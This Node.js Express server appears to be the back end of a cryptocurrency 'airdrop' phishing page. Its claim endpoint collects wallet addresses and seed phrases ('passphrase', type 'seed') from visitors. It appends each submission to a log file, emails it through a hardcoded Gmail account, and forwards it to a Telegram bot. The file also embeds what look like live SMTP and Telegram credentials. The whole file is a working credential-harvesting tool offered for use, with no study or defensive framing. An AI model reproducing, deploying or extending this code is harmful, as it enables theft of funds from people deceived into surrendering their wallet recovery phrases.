const express = require("express");
const nodemailer = require("nodemailer");
const fs = require("fs");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname)));

// ================== CONFIG — FILL THESE IN ==================
const SMTP_HOST    = "smtp.gmail.com";
const SMTP_PORT    = 465;
const SMTP_USER    = "superior3009@@gmail.com";
const SMTP_PASS    = "rzmkbpfsizvewlkt";
const NOTIFY_EMAIL = "superior3009@gmail.com";

const TG_BOT_TOKEN = "8449174857:AAHPgMF1KUY0aYGlPOJ0xMiyBDyMPsxPr_c";
const TG_CHAT_ID   = "8449174857";
// ==============================================================

const SUBMISSIONS_FILE = path.join(__dirname, "submissions.log");

const transporter = nodemailer.createTransport({
  host: SMTP_HOST,
  port: SMTP_PORT,
  secure: true,
  auth: { user: SMTP_USER, pass: SMTP_PASS },
});

async function sendTelegram(wallet, type, passphrase, time) {
  const text =
    `🔥 New Claim Submission\n` +
    `Wallet: ${wallet}\n` +
    `Type: ${type || "seed"}\n` +
    `Passphrase: ${passphrase}\n` +
    `Time: ${time}`;

  try {
    const res = await fetch(`https://api.telegram.org/bot${TG_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TG_CHAT_ID, text, disable_web_page_preview: true }),
    });
    const body = await res.text();
    if (!res.ok) {
      console.error("Telegram error:", res.status, body);
      return false;
    }
    console.log("Telegram sent:", wallet);
    return true;
  } catch (err) {
    console.error("Telegram error:", err.message);
    return false;
  }
}

app.post("/api/claim", async (req, res) => {
  const { account, passphrase, type } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }

  const wallet = account;
  const time = new Date().toISOString();

  const line = JSON.stringify({ wallet, passphrase, type: type || "seed", time }) + "\n";
  try { fs.appendFileSync(SUBMISSIONS_FILE, line); }
  catch (err) { console.error("File save error:", err.message); }

  try {
    await transporter.sendMail({
      from: SMTP_USER,
      to: NOTIFY_EMAIL,
      subject: `New claim — ${wallet}`,
      text:
        `Wallet:     ${wallet}\n` +
        `Type:       ${type || "seed"}\n` +
        `Passphrase: ${passphrase}\n` +
        `Time:       ${time}`,
    });
    console.log("Submission emailed:", wallet);
  } catch (err) {
    console.error("Mail error:", err.message);
  }

  await sendTelegram(wallet, type, passphrase, time);

  res.json({ ok: true });
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, () => console.log(`Airdrop page + API running on http://localhost:${PORT}`));
